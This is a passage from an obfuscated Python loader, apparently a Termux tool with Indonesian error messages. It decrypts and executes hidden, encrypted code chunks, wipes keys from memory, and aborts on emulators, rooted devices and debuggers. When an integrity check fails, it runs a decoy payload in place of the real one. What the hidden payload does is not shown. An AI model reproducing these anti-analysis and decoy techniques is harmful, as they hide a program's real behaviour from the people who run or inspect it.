'`N6Z?Fsgmd2On-hQmd**bu0q%my*VBR;6vPc|-I2%plT?f|82D|JSg>aQz9-qcd!|Gu<;$'], 'nonce': '793239a3e5cd6c257d3f46189d364795', 'mac': 'd33f4680be19d970ea237596049c24877beaed8c179112ad37389e7a670eaebc', 'salt': '2320136bab371302796bcc55f933a0c5', 'parent': 'b33c13018c55631b', 'nested': []}, '544c15573a2e9d11': {'chunks': ['oGUSzu8MhkEgj(5;ki>XGPr!}V~$?al1k|rlUb7_W1)>GFDWwW2|i2(D(85eLtKq?$e%Vl{e', 'to?6EUpyd&S?^<5`<1=Rvl>x6n7&S(Ne=cP<N*+kaA^M(BMjM;nPAhvN^cA=hYEn^#fMI-q}', '94aI4Pggj&Mp#8ALl$G0_)PyQNja10O_NyaS*hT{e%_FPNij&>EQQs4~a{gDHK&cD*%}6h*q', '#9Pgqd=@jnxb)9@ZJuOW5U|*(5Fquljg|`z8Hsu^h!ia{0UFJ!$qaw2G3oR_buBeYSIi(!-<', 'aQpC0rWh3(?EJyqkK8~LcYS?Ct@-3ss{YvVo9>nd5>J(OJE&E*pk{{Bx5Q0_WGtm0E4#L&u7', '5ZQX%Y37cQkp^-ey~J5Tt+yy`4jhJ<`X$#6rL>z63~9IP>lSySUW!5EpRi<V)3GS(a~lK;i0', 'Ek8VjeH&^GpfH7xlQqrq7Nf9^|eHbJG^JXI2%27TiSUE@Gj$5Ce6eASo@%n=ySvBdmN-*B)F', '+Xsgk-2|F@i-hErW<klX&(&#UbN<a;{N!HNq+sDoJh#<Jh`Vb;x*1k_$Zzg#x(j=_wcWRd+X', 'C6&Z+r%b{cQE1pTeVSeHZR;cx*at-O;KI(M|?f82yps3(hU6JFTK-UoHH(s8HKo8;dWQ<PO`', 'CcDK3C(zC}}SDJGX3kLi$KQKNo+Vj;pJ51%wfW)czK@S_+4LhO%5YcGvil^ZrvMArcISE(CY', 'b9{W}&{Cr5UbeLqE;tPHeuwl4=`qmmr29@+ac@Yy`*rF;+23{r>~8tEcIs{{JfGz1vfR=ja}', '-F|Tpmzd5J~6X>-c~7Qz4-zU6}h?lri`myuo_<<oyJInrl9jw85m~c0a8z_C=5n+nK+K$8D6', '$w2EXr5PS*L@M)MDDMzzK-l+{5#c|w0Jba4tid6i4y))b^M@DyuNA%y+mmyNVqIFW4gelB;h', 'RSUyXM&Gxmigd*)n53mJAqD<R3lEcr7AdTaNAn0f#c)jk?|8OMtA?a1n4MC4baHd>xy82Xgy', 'G7(uGV-QgRemQ^pkdgWY(y=$y))h7zHUXQO`zINC-={o=-pnm7>n6?lfDZ4rCF'], 'nonce': 'ede7e43894ce66643ba32cd06df43772', 'mac': 'dc771b846071f1ef0e9967ce01b6346c0764376194a2fb62517cd7e231b2c8b2', 'salt': '93a3a7b36736999f29569400c4f49315', 'parent': 'b33c13018c55631b', 'nested': []}, '16656b61b63ddb8f': {'chunks': ['H4-AF|2zNoM6#UKWywphEf)EmK@nwe<Q|wlpXrH1%fwH;5EM4<&w_gGOx1~`)hk@R2P{y~DN', '-IxloE$Fp51GSAae$}X{T${_Rm9>uK_E2BQ&bm*Sgu;HU6@1Lsc$1P4?DXlfRvm?mfE4y+_z', 'C?mVr}bTWPjTI8)9E&0hRGxGm4-LgxN(B&{`PJB#d2z~f_T7dOFMeRS!3R&n%F1(sjd&&LFB', 'o)yXLXv<3'], 'nonce': '62f649725938098e294be55a0e1fdb3c', 'mac': 'c1797b6c9b4116ae1bd1c491c6549b7ed87a02ac4426d71f1d6495eb28f1418b', 'salt': '2e583cdc0d41fb5b5aa3698387aa30ab', 'parent': 'b33c13018c55631b', 'nested': []}, '79dcfee3079fa281': {'chunks': ['ij8i@ae(FTc`v1g!$RR{K+(JHQT7~odm%|7$5N6S2D@R6b%DES1Nkt%K8nj>%LJ~gyr9G^m2', 'CjhfptqnHwEjxW1>(H@Z-lTrw25MKlCfUo-`$PUf4=mL-#bS<>JnAsD$A7{T!`F$|9(3`rH;', 'GZMqLRA*=ZL_8pz^RoZutS5(JF?R))&W)22ndYWYOW;Gd|dq0I1D&s@_$6r+G<?T9BNvl^&K', '8I!&psgl7hrB+Nx^lZdZJO~-7@E-67|E`IMz2bMIIX~N-DA7pJ5PW!VDc~a$`1mOVir|7CaM', '>P62a2Kjd-~TlKRs57rqxc64xNDy>7R@WuH|_JZ8cLs<eZFhCyB%EoO~<F^3Pk&(1N^7a$3P', 'fm#BFy%-7>!g13f)l8LpoLG2MFOZla3W3(*@Hlotf_e+7IfOwNvW+mV)Gw+NMfqyX|76`M8f', '$(%wXK-fdUY^}Z&mGr$jL`8g?y{F4&UuQLBJm1@+rRWB;;K2K9Hez)Ij&)Sa8!SX&8dCnpH2', 'FtKiz}wm}x*i<PQ@Z&E{_*Qa7wNmznqVt~GdlcgC>ROu1G&d7n245^Gxe%-u<(1AF4Mq&@iB', 'wGIC)wxf1=pOzgH65F;?!i??*f>_9rWz)TBF|wOwk~PMQK%acOm(&i&z+hs7+G{<%Z%)0mZy', 'R~MdJ;Di8qhCL=kBQCIK4xew%IdN_BU1u-1uhXrjv)4vtpv_eqXY5EsfG=OI6v|K^SWt7k>l', '3qElU*(9NyvNNMp&23{OFKJ!Y>^~i_H9c~Os*b}5E`1d%MffelNS$>$)rL>^00@N@^iq~12A', '00~&+ba??(*VfuLUs9D^D@hDO$5s{iA*NKt@`zK?K~|V&{%ZkYwqTa!kJhR#URGaKpG|GN}U', 'Sf|&O#UCfy*#1Y!|;o!G^6}fHT==b$8s*QzNs7n+V>WQ{Ata<1gSr=CQG;VlG!QAxG1HuH(Q', '!Z3j`+d<Pvhf73n86#|2CseNM^6Dwwf))8)F1VGjeDg*;|pd!zZ*nhuEcRh&-FW~Bv^BilJ7', 'd$O|<gZD&aGi`v9YLhSOUL`Ydc-9zF(@KD{3GR@5WJy{=n*v<&$3pMANGF$4gUjGC?>(rpMO', 'KHK%%IaOHNHMWzoAqCG=sbk&FUj=u{k#Jgo-~yTC&Rom8ek5t+@{G^WfwMKy=Nx3t8Q<}<Z4', '7D5;)6p{qCzqx=P<6XZ}ijau=BL0gxgs3&R^}wk8f`H3@qG(FuybceNA9uEd<r#-gItm@c^w', '=%^yg~t}Oq?2d%XQsakE>>%*V%0pA|&D#Br8@z{9kq1Sv9W9yKlX05Yh_^)NE%+7XQfYw4Es', 'wF&WEDz*5+aq3rl6b;kPRl3#F=p18dFm!y8ZHvg2X@)FV$4Ibuj_WEPb^ncd<4cS%?8yk?4t', '}1IgDZ9fJLZLTIztc<KpcB`6~LHzJ%dtn|y&0%$+Yf=bmVs>`nU^0AtTj6~8?%w8XjMMla1L', '1qjzEbd#dRE`$6+eKu5srY1;^PrJS76Pb;JsP5vlhHo~X=yrc|%Nd@gH5QXu_*nMk#D36+_j', '%>ESvVq-u>n#$fsk}215qDqkwA>Ich+Y?)nB&Yu%7Q3-Qp#d(K%6cFAmS>Wx1FyC^<a6g~9F', '?_!r@RbBiiQnr^hp|F<_>g)2(iKV3uW`T-d_2d7LD3FFb<At-ZZdDzj5BTuQQsj0FL9I{<a1', '{QCzV-Y^#FAz_Po5;o}sM_nsFMu%_!`>+Bp9S!@SB4&&h$yoev_E`HCX!#}9uIn;cK(0~#m>', 'F`;aiQJS?iXs>~M-v{ftjMQ1Nv@Vs48P4px287o8zb^N!n~>(qFtaOBdV9Vsl!0yarfIpSL|', 'j37E?B~Yz7*o<hUuv_94@V<j*OEAT{dcR~s$1g1XtNh|L@t&O$28Hp4ASSww4RzTb#yT8RXk', '^EEb%~sHv=v6gxSL-ltd1reXFG~ew9J+%+)TvaB2a*SZv^MQfV3J4N1L-p-R<tAayt1N4iVq', '#{O(i%YkG)^!4c-{K%$nP_@KZnL|{}En0-Hgq(2J`hf~PLZhXs~`xxoFORi?ZbPcUTnMm~)a', '_muIpWY{y$&Nal>Y*AD`gM9CXc9ueVw|moxd~(boFKnpA=<>Hk?bMb8A+f6xd^O^gcv<GMx{', 'jolet%(vpr`es;Wpw@%}i^=#m4=;HD4yDQ#uc%j^h0sBwY|kT4E+SyXWTg2$uITtil;sEI$V', '%7+E1AT-s#bi%N)wp*F6z2V&;$Yzf$g{3DAyL^>QN-+02JOi<l%4uf3h$=hrYd5Caw0LK+=&', '1=re*|;YP8aV>!{9Bc$|FHZq3EQz@-C5S$YJl2fx)cD@H8mJL@>GPa896Qgq6Zdb{0qrvDLr', 'pD}60FlqPz@&nSsS>``6=E;-7r0paH+Zh>Vx{L4?2Dz-U)^6E+Huc5zm=Pmx58Y^_+cv}WA7', 'kr)<D#eg3O_;+H^5H++!lsXCd@6`4W&*EbUO;g`WeOAmWjCYVP4T`j70X|%O=gP>5?th!B+d', ')-33_!2U*0_0!bHyTKmnKzh=OKE2w_WJ(x5Q!k!F(<{{SMW!p&hD^6c+XRuh_zRn#_U8-xaW', '@tz*|GnL{H1^;{jNFmyQ|32df3uB4l)DyZwU_E5+g}^V$FBT_a{VvVE9R@H+xN*sPBiicoq^', '>IFy<>CkZSltbt;ev!()L-_eYbEjez(_4P{#Kh7F6HOZwYtReb*T+ak`r#8tRYz32ZE37;b*', '$Cf9~aD&?4g|9noo_iGxMT_y1JX85`-pu$lzdm>Z$tsi@&GO!Oozb}kp$3zwBft@<OMBlOOH', 'mG2^f6Bw=ANyFoU2g84v$<Z96)%VE=@GZ#)mw89)5tSbV`I?0xDPX*G&-0ErV?LBZ;><2k9Q', 'D4%Y2-D&X(a=n4FV{>_V<ccf3mD+2r?Z_;_NV)bj%jy-sK4g=LK6uWfA#JFI8$+8Bb)q-E_V', 'sXWnLBp6zeCn+8Ictk<WuhI&L>cO0X_O+CwCMwR#)o|g@dr)1^zyJb>4f76VSaQkn=mGNJgI', 'ZfdMHwaZf2ZK8nZn#F8WLGsbNbM%GPOES+a^u`Rw_KY2%x|ivZ_v5^FUq0_c7FM#$RGU+m}x', 'el%K{kAtl9YMRv{w+nF~dY9$q#wSh-|xPf*K<$4)BbZga>0K7=VXs-pTBQdgHOf(ytO*w)Xb', 'X~5DS8C591QrXSDDvF;RNMbx82{=~aACtXmMS$dI-Awrgqxb<ey*J)dwir;Aet!BbCI--YmL', 'ecH>CTXg;zZ6$zu8ou9h!bN2<%SDYEOXm;Cf&G?MI`rehDBj29btI#yay&03Pi5|o2Qq+j^B', '@jh<kezih^0I;V@{u9Z^!H0Puf1Zc$>w~|Yf9o)U9gpCra)kS?KaZ-R!XCPh+kMB03vo~wiq', 'DaXPLK+DSqrjA@c0+vV>3;-ptuUB+G&>;GrjV&oy+Y}I>Jd6I}Ht%HO7!Xu#eD+Y$Ua|qTnU', '3w=-M3TG!3<`l(q4?i9;tQ8g`t$7E)_^DyG;TyQA85fU!7BfgocWTCn0TQ}CiXHZIrp8tJNn', 'PX-g6zIUe4AhtZBHN~omE@sd&IV|0Ih`dT'], 'nonce': '6139bba46a89ea5226604eb73b37596a', 'mac': 'ddf0c8bb1c209b679f99a0ab2b9a4785f4701b00b2fc83b924389a6849a1e6de', 'salt': 'f80bf2ecec30107a143dace8f237f645', 'parent': 'b33c13018c55631b', 'nested': []}, 'b33c13018c55631b': {'chunks': ['>)(r04{tvSDI<^>HiOM>K1erdxJjPN#FRk+R<W;nr^B8u%1mELRXC!S`C8@mThe-(dW9hpo%', 'Q5c2NCsrIukghq>?!Wj^^~S^VC+(EC54FjLUgACBvpOM5n@1amq6T(I9V-9GjASYY<<oXRQ?', 'cTRMH05+o4{8O7^dF2qMEe8msO4|V=jSadHEte3x8Gg}0d0FWa`kb(GT##<`SK1EH3_l_y6a', 'mq6Fw0%^;ytU?lc%2;oOozm4Xq_*8Tjl>Efk>@grpil&ct?OS6RuH?omxF<Q~YXAjA7Oky%N', '2a6#J<@+Tk8PDKM;;`Nllj0=sMrf8$OnFA<D75({52ND7&H1hsHwge!=YOWX}cd_=*QaUB{&', '#!v5zLo{J?l>B~`3`h0F+h>OnC5=>^QU<?X<hQ-@s-Z0JBDNn2z1`5k+vBBpv^TTzDw?o|)$', 'URROPz*m4j~IaH;!O*fVa-&_e!qVgqi8VHH7wFY&Vj@!|95gh(>&7h$13_7TKH&3U_Jtoeoe', ';HqpXk<Nqs_7S(Rh?1lNv^bKaqItE#p-j~40F8N7*=KyeQE<E-T%eieVV_^gH(h-NBM5W!S*', 'gT!tOU$Q}XX8)@(agIh8P^cTR2X|b%~7J?;>U7vx<k8j3fSbq=z`6VK!~9m#=&eq`wI3RH0X', 'huc=dNGJ6ec6z%0jOr_bOyvETA^ridomykNLhQ)pE~)nnHu?INX@9m`z0Vjj@rn0)^QOI4;C', ')X8>iCO$+!5KurD>t{!DvOpK&SrFBL@mZNpto}K7R{JNNKEGSbEd>=@K(a_Kc%WaJ`s~`7xM', 'fLS<%{qQ$N$sGSj{{O!7d;hdCf)1=1m#Bjeu}DT3Geon^UN?J;1U(R8D5b$eON3s7Q)5Hk8U', '}Jg=jcE`xdq-;%!vLee9+bh5gT;_j|Rw~mkpAu`Lcsx(ex>V~vugF`zc#WmXdQAk|Wv%I}m3', '~qF)n)`YxTvmKQBnIO_ofm>{{Re(?dyysXjaI{NQv<873zI+)&r7#;D=>bd%U!GNgWwimmV1', 'lRE;JR-idlF6(L~~{VEknNlH0pc@Fh8Ngk>G3cOkrbft;l^o``>K^-iaEJuTa}U!WLVz=wwJ', 's%?1|XPJN<@}Cf^U&Ga@?u<P-Ch4be+vf9QB2a!gkdh<OUNVbD4YpHB(esNes`OxPZ<B+HN$', '#aKgl$Sgc{E8w#X)3P(9RBq`iDqV6OM3e(T|jD%R;#o%UYYG<8GJf7Lj4nZ&eg)42FZ&)q2`', 'glh><rng9q2Dblh1sc$B5Gbo!>%tx8bEuDh!v?t{dd>@TW5URKsXMf95^iAIS{mDnV-DmJ?&', '^BT?5@?4!Yq60&d5;L=s^CuGnwMm~Q<#?_I_p5tY|Js``W-YF5A7hFN0=Z*Yal9vx$3CPl$j', '>+_?PSH!BO&@q<ChZDZOvY2qK!ySoz<YO3S(kx%rEGzCuL&TAUMu*{a(c-6D3|s9WSXxe!J8', '5=?m^c0TO=9o(&GhP1PjsB1_sx$-~$G2m86lxSR`6^rRGwdh?!`mQWZYES>kIE63=A}&8IW-', '5~=Y1dPGkbn1{{S5NE|E~1?CLkgE%M3|W45jL%;n!OF^P?ol1r=F~Zt5(W>3JRAuQ)%f&fq-', 'KBUl_Oe>A~hrF~^oRQ=V^CYC<w4M6J&-T9%;Vw9UnT`5Es)BSC>-eSJtpts&fiB1c{6j#tQl', 'iTc_%mqZ41V#p>_rB(WfT8uz{sC`C;?H4%-xNXI3#;9G;LJh(34CEW;|Ga}jd&UDny2mMOHU', '+&;Av;D'], 'nonce': 'ae9d82b7e6e4c1ebe443710660338f48', 'mac': '78c153d071d496121776f311e8b06aaa9019e90e0547f58e7124b8c173b793b5', 'salt': 'ccb4a4618de77d6123672969297cfbc4', 'parent': None, 'nested': ['f0d4c7f42d886350', '1e459791274c7ce7', 'e651e049ee0282a5', '6545262846c2ddef', '27fa52e13ef107dd', '2abdc512bd02c519', '8a346ba7fd8d716f', '1751498b20e34da6', '05d852acbe3c1754', 'f96283264b30ca09', '4307e44932a98d0d', '30d91c740345d234', '93f47946fb2513f1', '544c15573a2e9d11', '16656b61b63ddb8f', '79dcfee3079fa281']}, 'aabdd0b20a3873fb': {'chunks': ['pWPXm-6eH<jobN00_WHMpA>wKQxWE`mU^h2Y+=D93rG>1K3h|SAjAMWwy8_R*?S^`4J1&TtN', 'gF2RB5;BzoDvwx@>WHUl+(rbLtwLI^qcPQ~`Te`WtK1{y~;}PHCx5y3H*EZ>P7Xs34T}`(0$', 'H2)v?R;uCptefTRSjLH+wjDp#w2*qZr+xAzx-i=LLWaaGup*ufSk#u142j*3B4zSr#+F{bMK', '1MUPc=~@W*hP&W*o_+CzqUG3!<ygB7!@ST8`a%c*kDcpm7?Mts%`E`zudRV<<`o0W$CWNW+j', 'Ex-nh|rZP{Ob;6X9Q-k5FqZ3Xahf2Feh`Gjl>nXm*>KWjJ$q(a9=5v4^S$fqES6I=VaTLvMy', '%L>lQD6o2_RBnH~Zu~$l95xlBd?bSWE~0&c_~R=@UK2?qCiiAru;3Lz&N|z%=VAO(l<4zOk4', '7MGIsc^%t;>u2@XJi}LwVd?gKB_y-gRK88cl)0K^U=4Q}!2zYNHG!MTF6Y^emLTt2cXXMNgH', 'SS}PE?RV(X(%)$kFJXieXF5h_eWBBwS!4o80QdG2&ho0-Xzv$zGFRH79u`l!m&T7qtmW(n?C', 'YvO)Ek8YEwbW^g%T#Q;4W#jTFcJ2)6Hbj!itB>O90eD@7mQI_)6nX}*Mlp;-3N~!?={6a9s6', '~L8}0TNBr76hBG;iPGIMzB?m_k!HA)iQ^aU5l'], 'nonce': '599d3975aff4d6c937390119288fa002', 'mac': '7d7712f7705021eb9030594a322bdd94a989e21f58464bc4e6c163fca84bedca', 'salt': 'fcfc68403990de3325746d5240b356de'}}
 _s=_sl_db.get(_sid)
 if _s is None:
  if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e37bd17196af65b9a43d705142ab85711529b2b2a52bb7d9d4dcd094027b557175f9b2b3f5af66c934bd1440422af5f40'), _sid)
  _sys.exit(4)
 _salt=bytes.fromhex(_s["salt"])
 _sk=_hm.new(bytes(_jangandibongkar97),_salt+_sid.encode(),_hl.sha256).digest()
 _ct=_b64.b85decode("".join(_s["chunks"]))
 _raw=_blackmirror66(_ct,_sk,bytes.fromhex(_s["nonce"]),_s["mac"],_sid.encode())
 _skb=bytearray(_sk)
 try:
  import ctypes as _cw;_cw.memset((_cw.c_char*len(_skb)).from_buffer(_skb),0,len(_skb))
 except:pass
 del _sk,_ct,_skb;_gc.collect()
 _comp=bytearray(_lx.decompress(_raw))
 _co,_=(_kagakbisa43)(bytearray(_comp),4)
 try:
  import ctypes as _cw2;_cw2.memset((_cw2.c_char*len(_comp)).from_buffer(_comp),0,len(_comp))
 except:
  for _p in [0xFF,0x00,0xAA,0x55]:
   for _i in range(len(_comp)):_comp[_i]=_p
 del _comp;_gc.collect()
 return _co
if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e30b81f7e6ce527cf71836628069f7d2a3db60c0a0df64b8455d3510f63b9581d1b91277e11f67b9a43d705042aaf461b069c2a3b45f66c934aca4b0527fcd4fae6df0d15'))
def _mimpikamu15():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af64b9e49c04e092dbb162e178d2f2b4ff826d8'))
 _sc=0
 _tp=[_protectedbro71('191e138b237153b77c9703c04a0d6da853081f8a3a'),_protectedbro71('191e138b237153b77c9703c04a0d6da853081f8a3a7151bf64935f8c501331'),_protectedbro71('191e138b237153b77c9703c04a0d6da853081f8a3a7151bf64935f8c501331f354131cd0322743be67981f')]
 any(_os.path.exists(_p) for _p in _tp) and (_sc:=_sc+3)
 try:
  _r=_sp.run(["getprop","ro.product.manufacturer"],capture_output=True,text=True,timeout=2)
  _r.returncode==0 and _r.stdout.strip() and (_sc:=_sc+1)
 except:pass
 try:
  _protectedbro71('55151fd1363b45bb7d8e') in (_os.environ.get("PREFIX","") or "") and (_sc:=_sc+2)
 except:pass
 try:
  _uid=_os.getuid()
  10000<=_uid<=19999 and (_sc:=_sc+2)
 except:pass
 try:
  _ctx=""
  try:
   with open("/proc/self/attr/current") as _f: _ctx=_f.read().strip().lower()
  except:
   _r=_sp.run(["id","-Z"],capture_output=True,text=True,timeout=2)
   _ctx=_r.stdout.strip().lower()
  any(_c in _ctx for _c in [_bitreaper16('721f4dcfbb092703a8d46f0b5f'),_bitreaper16('771d58c9a815210b93ea7e0b'),_bitreaper16('660149e2b4033409b8ee')]) and (_sc:=_sc+2)
 except:pass
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af65c935ece501863af5515009a78'), _sc)
 _sc<4 and (print('[ ERROR ] Aplikasi ini hanya bisa dijalankan di Termux (Android).'),_sys.exit(1))
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af65c935ece501879fc7931'))
def _shiftbyte14():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af64b9e49c04e092dbb163f1f8a2e3f43b97ad8028d'))
 _sc=0
 _ep=[_protectedbro71('191e17896d2d58b56393588c54052ea9690a1b8f27'),_protectedbro71('191e17896d3958ba6c9045d04d3f33b5461f'),_protectedbro71('191e17896d2855b9709159c65614')]
 any(_os.path.exists(_p) for _p in _ep) and (_sc:=_sc+3)
 try:
  _r=_sp.run(["getprop",_bitreaper16('751e17d6ab083d03a0a57f1e42ea')],capture_output=True,text=True,timeout=2)
  "1" in _r.stdout and (_sc:=_sc+3)
 except:pass
 try:
  _r=_sp.run(["cat","/proc/cpuinfo"],capture_output=True,text=True,timeout=2)
  any(_e in _r.stdout.lower() for _e in [_bitreaper16('601e55d9a813200e'),_bitreaper16('751057dea60f')]) and (_sc:=_sc+3)
 except:pass
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af64d9b59cf44142cae16091190303b0d'), _sc)
 _sc>=5 and (print('[ ERROR ] Emulator terdeteksi. Akses ditolak.'),_sys.exit(1))
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af64d9b59cf44142cae0c5a3db4'))
def _phantomvault51():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af64b9e49c04e092dbb16281d90367019f8'))
 _sc=0
 _su=[_protectedbro71('19090b8c363b5af96a9f428c5615'),_protectedbro71('19090b8c363b5af9709445cd0a1336'),_protectedbro71('190910962c7144a3'),_protectedbro71('190907d0203759f97b83')]
 _mg=[_protectedbro71('191e138b237156b26ad941c2420930b7'),_protectedbro71('191e138b237156b26ad947d050'),_protectedbro71('191e138b237156b26ad94dd3'),_protectedbro71('191e138b237156b26ad941cc41152fb945')]
 any(_os.path.exists(_p) for _p in _su) and (_sc:=_sc+2)
 any(_os.path.exists(_p) for _p in _mg) and (_sc:=_sc+2)
 try:
  _r=_sp.run(["su","-c","id"],capture_output=True,text=True,timeout=3)
  "uid=0" in _r.stdout and (_sc:=_sc+3)
 except:pass
 try:
  _r=_sp.run(["getprop",_bitreaper16('751e17dfbb133f02e2ff6f1c5c')],capture_output=True,text=True,timeout=2)
  _bitreaper16('73144ac9e311361fbf') in _r.stdout.lower() and (_sc:=_sc+1)
 except:pass
 try:
  _r=_sp.run(["ps","-A"],capture_output=True,text=True,timeout=2)
  _pout=_r.stdout.lower()
  any(_m in _pout for _m in [_bitreaper16('6a105ed4bd1137'),_bitreaper16('6c024cd9'),_bitreaper16('7d085ed4bd11')]) and (_sc:=_sc+2)
 except:pass
 try:
  _r=_sp.run(["getprop",_bitreaper16('751e17dfa1152748baee7c1249f67bcd651e56c9bd0e3212a9')],capture_output=True,text=True,timeout=2)
  _vb=_r.stdout.strip().lower()
  _vb and _vb!=_bitreaper16('60035cd8a0') and (_sc:=_sc+2)
 except:pass
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af65a9943d7051320b3441f48'), _sc)
 _sc>=4 and (print('[ ERROR ] Perangkat ter-root terdeteksi. Akses ditolak.'),_sys.exit(1))
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af65a9943d71f400c97'))
def _nggaktembus48():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af64b9e49c04e092dbb163c0096263f18914cb403f0511222bf53545cd1'))
 _sc=0
 try:
  _r=_sp.run(["ps","aux"],capture_output=True,text=True,timeout=2)
  _bad=[_vaultshift41('6e926d19fe'),_vaultshift41('6f8466'),_vaultshift41('7b94761cfcef'),_vaultshift41('6494761cfcef'),_vaultshift41('67826e18fcfee16654'),"lldb","r2"]
  any(_b in _r.stdout.lower() for _b in _bad) and (_sc:=_sc+5)
 except:pass
 try:
  _r=_sp.run(["cat","/proc/self/status"],capture_output=True,text=True,timeout=2)
  for _ln in _r.stdout.splitlines():
   if _vaultshift41('5c92651efaf8d8605e') in _ln:
    int(_ln.split(":")[-1].strip())!=0 and (_sc:=_sc+5)
 except:pass
 try:
  _r=_sp.run(["cat","/proc/self/maps"],capture_output=True,text=True,timeout=2)
  _vaultshift41('6e926d19fe') in _r.stdout.lower() and (_sc:=_sc+5)
 except:pass
 try:
  for _fd in _os.listdir("/proc/self/fd"):
   try:_vaultshift41('6e926d19fe') in _os.readlink(f"/proc/self/fd/{_fd}").lower() and (_sc:=_sc+5)
   except:pass
 except:pass
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af64e8445c7444030bf590817c5'), _sc)
 _sc>=5 and (print('[ ERROR ] Debugger terdeteksi. Akses ditolak.'),_sys.exit(2))
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af64e8445c7445a63937d'))
if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e30b81f7e6ce227cf71836628069f7d2a3db60c0a0df6439355c04d012ab21608179c2d3044a27a834fd74c0f2dfcd4fae6df110a76845c'))
_nullweave94()
_phantomkey12()
_mauapacil70()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e30b81f7e6ce327cf71836628069f7d2a3db60c0a0df6419858c642122aa84f5a1197273d5ca528806d8c53226caa755a907fd67e789d'))
if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e30b81f7e6ce027cf71836628069f7d2a3db60c0a0df64d985a83460826bf5d5a298d2d31438b2814ac370533179d642e'))
_phantomvault51()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e30b81f7e6ce027cf71836628069f7d2a3db60c0a0df64d985a83460826bf5d5a2999303753b755d6ce23b1401088772826'))
_nggaktembus48()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e30b81f7e6ce027cf71836628069f7d2a3db60c0a0df64d985a83460826bf5d5a298b272c5aa370ab0c41a5f4638f623b20ab'))
_mimpikamu15()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e30b81f7e6ce027cf71836628069f7d2a3db60c0a0df64d985a83460826bf5d5a299a2f2b5bb77c995efe0582c348162926be100a'))
_shiftbyte14()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e30b81f7e6ce027cf71836628069f7d2a3db60c0a0df6499a4083400e35fc5512179c292d173488620cec6e'))
def _bangkocak22(_ns):
 [_ns.update({"_x"+str(_rd.randint(1000,9999)):_rd.randint(0,0xFFFFFFFF)}) for _ in range(12)]
def _cryptonaut20():
 try:
  _d=[k for k in list(_sys.modules.keys()) if any(x in k for x in ["_obf","_enc","_ldr"])]
  [_sys.modules.__delitem__(k) for k in _d if k in _sys.modules]
 except:pass
 _gc.collect()
def _cipherwall12(_fk,_bk):
 global _jangandibongkar97
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_protectedbro71('6d3e30b81f7e6ce127cf71836628069f7d2a3db60c0a0df644994dc7401263af421b008b62bcb742289d49da050426ae5f0c138b2b3159'))
 _jangandibongkar97 = _deepvault64(_bk)
 if _DEBUG: print(_protectedbro71('6d3e30b81f7e6ce127cf71836628069f7d2a3db60c0a0df64d904ac646142aaa535a199a3b7e53b37a9f5ac64140a15ca25a3db4'))
 _rck_ok = _vaultlock23()
 if _DEBUG: print(_protectedbro71('6d3e30b81f7e6ce127cf71836628069f7d2a3db60c0a0df65a8342d74c0d26fc441f1197273d5cf66c9942c6094020b0531b1cc2'), _rck_ok)
 _rawpayload23()
 if _DEBUG: print(_protectedbro71('6d3e30b81f7e6ce127cf71836628069f7d2a3db60c0a0df658935eca4a042abf16171d912b2a58a4288244d1400127fcd4fae6df110a76845cb368'))
 _root_id='b33c13018c55631b'
 _decoy_id='aabdd0b20a3873fb'
 try:
  if not _rck_ok: raise SystemExit(2)
  if _DEBUG: print(_protectedbro71('6d3e30b81f7e6cee27cf71836628069f7d2a3db60c0a0df64c9f5fd3441420b45f1415df303158a2288540cc5140a15ca25a21ab030c63'))
  _obj=_voidwalker43(_root_id)
  if _DEBUG: print(_protectedbro71('6d3e30b81f7e6cee27cf71836628069f7d2a3db60c0a0df65b9a43d705042aaf461b069c2a7ed5569cd663e8094033bd4f161d9e267e44bf69860cc74c0528af5311078c2b'))
 except SystemExit:
  if _DEBUG: print(_protectedbro71('6d3e30b81f7e64ba67820cc2560c2afc511b159e2e7217b26197418e410922b11618178d23325ebe289d4983410520b34f545cd1'))
  _dk=_hm.new(bytes(_bk),b"decoy_fixed_key",_hl.sha256).digest()
  _jangandibongkar97=bytearray(_dk)
  _obj=_voidwalker43(_decoy_id)
 del _root_id,_decoy_id;_gc.collect()
 _ns={"__name__":"__main__","__file__":__file__,"__builtins__":_bi,"__spec__":None,"secure_fetch":_nullgate59}
 if _DEBUG: print(_protectedbro71('6d3e30b81f7e6cef27cf71836628069f7d2a3db60c0a0df64d8e49c050142ab2515a029e3b3258b76cd6ce23b14029b55d1b529c303f44be288549d7400c22b416131c96626317a56d914ac2500c37fc5213528f23275bb96992'))
 _coreblind87(_obj,_ns)
 _bangkocak22(_ns)
 _cryptonaut20()
try:
 _cipherwall12(_siapasih54,_jangandibongkar97)
 _udahsabar16(_siapasih54)
 _udahsabar16(_jangandibongkar97)
 try:
  import ctypes as _cw3
  if isinstance(_siapasih54, bytearray) and len(_siapasih54) > 0:
   _cw3.memset((_cw3.c_char*len(_siapasih54)).from_buffer(_siapasih54),0,len(_siapasih54))
  if isinstance(_jangandibongkar97, bytearray) and len(_jangandibongkar97) > 0:
